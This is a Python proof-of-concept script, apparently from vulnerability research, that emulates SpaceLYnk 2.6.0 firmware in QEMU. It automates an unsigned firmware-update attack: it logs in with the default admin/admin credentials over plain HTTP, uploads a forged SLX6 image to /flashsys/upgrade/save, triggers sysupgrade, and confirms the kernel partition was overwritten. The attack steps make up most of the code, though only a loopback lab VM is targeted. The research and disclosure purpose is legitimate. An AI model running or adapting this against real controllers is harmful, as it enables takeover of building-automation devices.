#!/usr/bin/env python3
"""B08-10 PoC driver: boot the unmodified SpaceLYnk 2.6.0 userland in full-system QEMU
(ARM virt, generic Debian armmp kernel, vendor rootfs as initramfs) and run the firmware
update attack over HTTP, exactly as the vendor web UI does it.

  1. log in with the vendor default password admin/admin over plain HTTP (port 80)
  2. POST /flashsys/upgrade/save with an attacker-forged SLX6 image   -> vendor check says "1"
  3. POST /flashsys/upgrade/start                                      -> /sbin/sysupgrade flashes it
  4. watch the serial console, the "kernel partition" disk and the rewritten rootfs

usage: run_poc.py --lab <dir with initrd.cpio + kernelpart.img> --img <forged.img> --out <dir>
                     [--hold]   boot and wait for <out>/stop instead of running the PoC
Every request/response is appended to <out>/http.txt. Only loopback (127.0.0.1) is used.
"""
import argparse, base64, datetime, hashlib, http.client, json, re, shutil, socket, subprocess as sp, sys, time
from pathlib import Path

GUEST_IP = "192.168.0.10"


class Run:
    def __init__(self, out):
        self.out = out
        out.mkdir(parents=True, exist_ok=True)
        self.logf = (out / "run.log").open("w", buffering=1)
        self.httpf = (out / "http.txt").open("w", buffering=1)

    def log(self, s):
        line = datetime.datetime.now().astimezone().isoformat(timespec="seconds") + " " + s
        print(line, flush=True)
        self.logf.write(line + "\n")

    def req(self, method, path, headers=None, body=None, timeout=120, note=""):
        hdrs = {"Host": GUEST_IP, "Connection": "close"}
        hdrs.update(headers or {})
        c = http.client.HTTPConnection("127.0.0.1", self.port, timeout=timeout)
        t0 = time.monotonic()
        try:
            c.request(method, path, body=body, headers=hdrs)
            r = c.getresponse()
            data = r.read()
            res = {"status": r.status, "reason": r.reason, "headers": r.getheaders(), "body": data, "ms": int((time.monotonic() - t0) * 1000)}
        except OSError as e:
            res = {"status": None, "reason": repr(e), "headers": [], "body": b"", "ms": int((time.monotonic() - t0) * 1000)}
        finally:
            c.close()
        shown = {k: v for k, v in hdrs.items() if k.lower() != "authorization"}
        shown["authorization"] = (hdrs.get("authorization") or "")[:6] + "..." if hdrs.get("authorization") else None
        self.httpf.write("\n$ %s %s  %s%s\n" % (method, path, note, ("  [%d ms]" % res["ms"]) if note else ""))
        for k, v in hdrs.items():
            self.httpf.write("> %s: %s\n" % (k, v if k.lower() != "authorization" else v[:6] + "..."))
        if body is not None and len(body) < 400:
            self.httpf.write("> body: %r\n" % body)
        elif body is not None:
            self.httpf.write("> body: <%d bytes>\n" % len(body))
        self.httpf.write("< HTTP %s %s\n" % (res["status"], res["reason"]))
        for k, v in res["headers"]:
            self.httpf.write("< %s: %s\n" % (k, v))
        text = res["body"][:700].decode("latin1")
        self.httpf.write("< body (%d bytes): %s\n" % (len(res["body"]), text.replace("\n", "\\n")))
        return res

    def boot(self, lab):
        with socket.socket() as a, socket.socket() as b:
            a.bind(("127.0.0.1", 0)); b.bind(("127.0.0.1", 0))
            self.port, self.https_port = a.getsockname()[1], b.getsockname()[1]
        net = "user,id=lab,restrict=on,net=192.168.0.0/24,host=192.168.0.2,dhcpstart=" + GUEST_IP
        net += ",hostfwd=tcp:127.0.0.1:%d-%s:80" % (self.port, GUEST_IP)
        net += ",hostfwd=tcp:127.0.0.1:%d-%s:443" % (self.https_port, GUEST_IP)
        self.disk = self.out / "kernelpart.img"
        shutil.copyfile(lab / "kernelpart.img", self.disk)
        kernel = Path.home() / "datasets/kernels/arm_virt/vmlinuz-6.1.0-50-armmp"
        self.cmd = ["qemu-system-arm", "-name", "B08-10-spaceLYnk-poc", "-M", "virt,highmem=off", "-cpu", "cortex-a15",
                    "-m", "512M", "-smp", "1", "-accel", "tcg", "-nodefaults", "-display", "none", "-monitor", "none",
                    "-no-reboot", "-serial", "file:" + str(self.out / "console.log"), "-pidfile", str(self.out / "qemu.pid"),
                    "-kernel", str(kernel), "-initrd", str(lab / "initrd.cpio"),
                    "-append", "console=ttyAMA0,115200 rdinit=/init net.ifnames=0 loglevel=7 panic=-1",
                    "-netdev", net, "-device", "virtio-net-device,netdev=lab,mac=52:54:00:08:10:01",
                    "-object", "rng-random,filename=/dev/urandom,id=rng0", "-device", "virtio-rng-device,rng=rng0",
                    "-drive", "file=" + str(self.disk) + ",format=raw,if=none,id=kp0", "-device", "virtio-blk-device,drive=kp0"]
        self.log("qemu: " + " ".join(self.cmd))
        self.err = (self.out / "qemu.log").open("wb")
        self.p = sp.Popen(self.cmd, stdin=sp.DEVNULL, stdout=self.err, stderr=sp.STDOUT)
        self.log("qemu pid %d, http 127.0.0.1:%d -> guest:80, https 127.0.0.1:%d -> guest:443" % (self.p.pid, self.port, self.https_port))

    def wait_http(self, max_s=200):
        t0 = time.monotonic()
        while time.monotonic() - t0 < max_s:
            if self.p.poll() is not None:
                return False, "qemu exited rc=%s" % self.p.returncode
            try:
                if self.req("GET", "/", timeout=3)["status"] == 200:
                    return True, "%.1fs after boot" % (time.monotonic() - t0)
            except OSError:
                pass
            time.sleep(2)
        return False, "timeout"

    def wait_exit(self, max_s):
        t0 = time.monotonic()
        while time.monotonic() - t0 < max_s:
            if self.p.poll() is not None:
                return True, time.monotonic() - t0
            time.sleep(2)
        return False, max_s

    def close(self):
        if getattr(self, "p", None) is not None and self.p.poll() is None:
            self.p.terminate()
            try:
                self.p.wait(10)
            except sp.TimeoutExpired:
                self.p.kill(); self.p.wait()
        if getattr(self, "p", None) is not None:
            self.log("qemu exit=%s" % self.p.returncode)
        self.err.close(); self.logf.close(); self.httpf.close()


def multipart(field, filename, data):
    b = "----B0810PoCBoundary"
    head = ('--%s\r\nContent-Disposition: form-data; name="%s"; filename="%s"\r\n'
            "Content-Type: application/octet-stream\r\n\r\n" % (b, field, filename)).encode()
    return head + data + ("\r\n--%s--\r\n" % b).encode(), "multipart/form-data; boundary=" + b


def disk_report(run, meta, lab):
    before = (lab / "kernelpart.img").read_bytes()
    after = run.disk.read_bytes()
    n = min(len(before), len(after))
    first = next((i for i in range(n) if before[i] != after[i]), None)
    last = next((i for i in range(n - 1, -1, -1) if before[i] != after[i]), None)
    klen = meta["forged_kernel_len"]
    rep = {"kernel_partition_disk_bytes": n,
           "md5_before": hashlib.md5(before).hexdigest(), "md5_after": hashlib.md5(after).hexdigest(),
           "first_changed_offset": first, "last_changed_offset": last,
           "first_48_bytes_after": after[:48].decode("latin1").strip(),
           "forged_kernel_segment_found_at_offset_0": after[:klen] == (b"ATTACKER-CONTROLLED KERNEL SEGMENT - B08-10 PoC - SLX6 unsigned update\n" * (klen // 70 + 1))[:klen],
           "bytes_0xFF_before": before.count(b"\xff"), "bytes_0xFF_after": after.count(b"\xff")}
    run.log("kernel partition after upgrade: " + json.dumps(rep))
    (run.out / "kernel_partition.json").write_text(json.dumps(rep, indent=2) + "\n")
    return rep


def console_extract(run):
    text = (run.out / "console.log").read_text(errors="replace").replace("\r", "")
    keys = ("LAB", "Writing", "Unmounting", "Erasing", "Rebooting", "Performing", "Switching", "Saving config",
            "B08-10", "finit_module", "sysupgrade", "Image check", "ramdisk", "mmcblk0p1",
            "starting pid", "init: ", "shutdown", "rcS K")
    lines = [l for l in text.splitlines() if any(k in l for k in keys)]
    (run.out / "console_extract.txt").write_text("\n".join(lines) + "\n")
    run.log("console extract: %d lines" % len(lines))
    return lines


def poc(run, lab, meta):
    img = Path(str(meta["forged_image"]))
    out = run.out
    res = {}
    basic = "Basic " + base64.b64encode(b"admin:admin").decode()
    xrw = {"X-Requested-With": "XMLHttpRequest"}
    # 0. no credentials
    r = run.req("GET", "/flashsys/upgrade/main", xrw, note="step 0: no credentials"); res["0_unauth_get"] = (r["status"], r["body"][:120].decode("latin1"))
    # 1. default password admin/admin over plain HTTP
    r = run.req("GET", "/flashsys/upgrade/main", {"Authorization": basic, **xrw}, note="step 1: default password admin/admin over HTTP port 80"); res["1_basic_get"] = (r["status"], r["body"][:160].decode("latin1"))
    sw = re.search(rb"SW: <b>' \+ \"([^\"]+)\"", r["body"]); hw = re.search(rb"HW: <b>' \+ \"([^\"]+)\"", r["body"])
    res["1_page_reports"] = {"HW": hw.group(1).decode() if hw else None, "SW": sw.group(1).decode() if sw else None}
    res["1_set_cookie"] = [v for k, v in r["headers"] if k.lower() == "set-cookie"]
    # 2. only the session cookie the server just handed out
    r = run.req("GET", "/flashsys/upgrade/main", {"Cookie": "x-login=1", **xrw}, note="step 2: session cookie only, no password (control)"); res["2_cookie_only_get"] = (r["status"], r["body"][:160].decode("latin1"))
    # 3. negative control: a file that is not a valid image must be refused
    bad = b"SLX6" + b"%8d" % 16384 + b"\x90" * 16384 + b"this is not gzip"
    body, ctype = multipart("fwfile", "bad.img", bad)
    r = run.req("POST", "/flashsys/upgrade/save", {"Authorization": basic, "Content-Type": ctype, **xrw}, body, note="step 3: upload an invalid file (control)")
    res["3_invalid_upload"] = (r["status"], r["body"][:120].decode("latin1"))
    # 4. the forged image
    body, ctype = multipart("fwfile", "spaceLYnk-forged.img", img.read_bytes())
    r = run.req("POST", "/flashsys/upgrade/save", {"Authorization": basic, "Content-Type": ctype, **xrw}, body, note="step 4: upload the forged SLX6 image (%d bytes)" % img.stat().st_size)
    res["4_forged_upload"] = (r["status"], r["body"][:120].decode("latin1"))
    accepted = r["body"].strip() == b"1"
    # 5. start the upgrade (what FlashSYS does when save returns 1)
    r = run.req("POST", "/flashsys/upgrade/start", {"Authorization": basic, "Content-Type": "application/x-www-form-urlencoded; charset=UTF-8", **xrw}, b"data=%7B%7D", note="step 5: start the upgrade")
    res["5_start"] = (r["status"], r["body"][:160].decode("latin1"))
    exited, secs = run.wait_exit(420)
    res["6_guest_rebooted_qemu_exit"] = (exited, int(secs))
    run.log("guest reboot (qemu exit) after start: %s (%d s)" % (exited, secs))
    return res


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--lab", required=True); ap.add_argument("--img", required=True); ap.add_argument("--out", required=True)
    ap.add_argument("--hold", action="store_true", help="boot only; wait for <out>/stop (max 900 s)")
    a = ap.parse_args()
    lab, out = Path(a.lab), Path(a.out)
    meta = json.loads(Path(a.img + ".json").read_text())
    meta["forged_image"] = str(Path(a.img).resolve())
    run = Run(out)
    try:
        run.boot(lab)
        ok, info = run.wait_http()
        run.log("http ready=%s (%s)" % (ok, info))
        if not ok:
            raise SystemExit(2)
        if a.hold:
            t0 = time.monotonic()
            while time.monotonic() - t0 < 900 and not (out / "stop").exists():
                if run.p.poll() is not None:
                    break
                time.sleep(1)
            raise SystemExit(0)
        res = poc(run, lab, meta)
        disk_report(run, meta, lab)
        console_extract(run)
        res["forged_image_sha256"] = meta["forged_sha256"]
        (out / "result.json").write_text(json.dumps(res, indent=2) + "\n")
        run.log("RESULT " + json.dumps(res))
    finally:
        run.close()


if __name__ == "__main__":
    main()
